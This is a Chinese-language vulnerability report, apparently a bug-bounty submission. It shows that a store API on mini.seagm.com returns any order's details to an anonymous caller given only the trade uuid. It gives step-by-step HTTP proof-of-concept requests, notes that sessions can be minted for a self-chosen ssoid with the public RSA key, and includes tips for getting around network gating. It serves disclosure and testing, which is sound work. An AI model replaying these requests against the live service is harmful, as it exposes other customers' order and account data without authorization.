# /api/store/order-detail 只按 trade uuid 查库 → 零归属校验读任意订单

## 原理
`POST /api/store/order-detail` 的查询键是 `(M-Store, trade uuid)`，**不**参与鉴权的用户身份。
因此任何能拿到 trade uuid 的调用者——包括完全无 token 的匿名者——都能读回完整订单对象。
同店的 `order-list` 则严格按 token 归属，形成直接对照。

## 前置
1. 目标店铺 `M-Store` 头值（如 `oppo-thb`；店铺 `loginType=auth` 时可用前端公开 RSA 公钥
   为自选 ssoid 铸 `is_auth_login=1` 会话，token 绑 `Device-Id`）。
2. 目标订单的 trade uuid（owner 的 `order-list` 可见；v4 随机，非枚举）。
3. 通道：本环境 IPv4 源被 `154B Service error` 门控，需 IPv6 源直连；
   `curl --noproxy '*'`（平台代理对 mini.seagm.com TLS EOF）。

## 复现步骤

### 0) 两个互异自控账号（证明 A 与 B 无关联）
```http
POST /api/store/current-user
M-Store: <STORE>
Content-Type: application/json

{"code":"<RSA_PKCS1(pubkey,\"<self-ssoid>|<ts>\") base64>"}
```
→ `{"errcode":200,"data":{"user":{"id":<uidA>,"token":"<A token>"}}}`；换 ssoid 得 B（不同 uid）。

### 1) owner 建单并取 uuid
```http
POST /api/store/create-order
M-Store: <STORE>
Authorization: <B token>
Device-Id: <B device>
Content-Type: application/json

{"mode":"directtopup","type_id":<tid>,"category_id":<cid>,"quantity":1,
 "account_info":{"playerid":"<PLAYER_ID>","email":"<自建邮箱>"}}
```
→ `{"errcode":200,"data":{"order_id":<num>,"redirect":"https://...payment-token..."}}`

```http
POST /api/store/order-list
M-Store: <STORE>
Authorization: <B token>

{"current_page":1,"page_size":10}
```
→ 含 `trade` = `<uuid>`、`order_amout`、`pay_status`。

### 2) 对照：order-list 按 token 归属
```http
POST /api/store/order-list
M-Store: <STORE>
Authorization: <A token>
{"current_page":1,"page_size":10}
```
→ `{"errcode":200,"data":{"list":[],...}}`（A 名下无此单；B token 同请求返回 1 条）

### 3) 核心：无 token 读他人订单详情
```http
POST /api/store/order-detail
M-Store: <STORE>
Content-Type: application/json
（不带 Authorization）

{"trade":"<uuid>"}
```
→ HTTP 200，约 923B：
```json
{"errcode":200,"data":{"pay_amount":<amt>,"pay_status":1,"trade_id":<num>,
 "order_id":<num>,"order_list":[{"recharge_info":[["Player ID","<PLAYER_ID>"]]}]}}
```

### 4) 六态归一（排除缓存假象）
同一请求分别用：owner token、他人 token A、完全无 token；55s 后再重放无 token 版本。
判据：三者响应长度一致（923B）且 sha256 **逐字节相同**，`cf-cache-status: DYNAMIC`
（非缓存命中）。另一店铺的兑换凭证单六态同为 901B 完全一致。

### 5) 阴性对照（证明是缺归属校验，不是开放查询）
```
{"trade":"<item uuid>"}        → {"errcode":200,"data":"fail"}
{"trade":"<数值 order_id>"}    → 同形失败
{"trade":"<不存在 uuid>"}      → 同形失败
M-Store: <另一店铺> + 本单 uuid → 同形失败
```
说明查询按 store + trade uuid 精确匹配、不按用户，也排除了通配/注入式读取。

## 判据
- 成立：无 token 请求返回与 owner 逐字节相同的订单详情。
- 不成立：返回 fail / 空，或响应长度/内容随调用者身份变化（说明有归属校验或缓存分叉）。
- 必须做阴性对照，否则「任何 uuid 都回 200」会把通配查询误判成本条。

## 失败时的常见原因
1. trade 用了 item uuid 或数值 order_id（线上只认订单级 trade uuid）。
2. M-Store 与订单所属店铺不一致 → fail。
3. 走 IPv4 或平台代理 → `154B Service error` / TLS EOF 假阴性。
4. 频控/串行太快 → 加 ≥1s 间隔。

## 影响
- 直充单：Player ID（第三方账号）、应付金额、支付状态、订单号。
- 兑换凭证单：商品、金额、状态、单号、时间。
- 唯一门槛是随机 trade uuid（128-bit、不可枚举），故定 medium；
  一旦 uuid 经客服对话/邮件/日志/分享链接泄露，任何人可长期匿名读取，且无法通过鉴权阻断。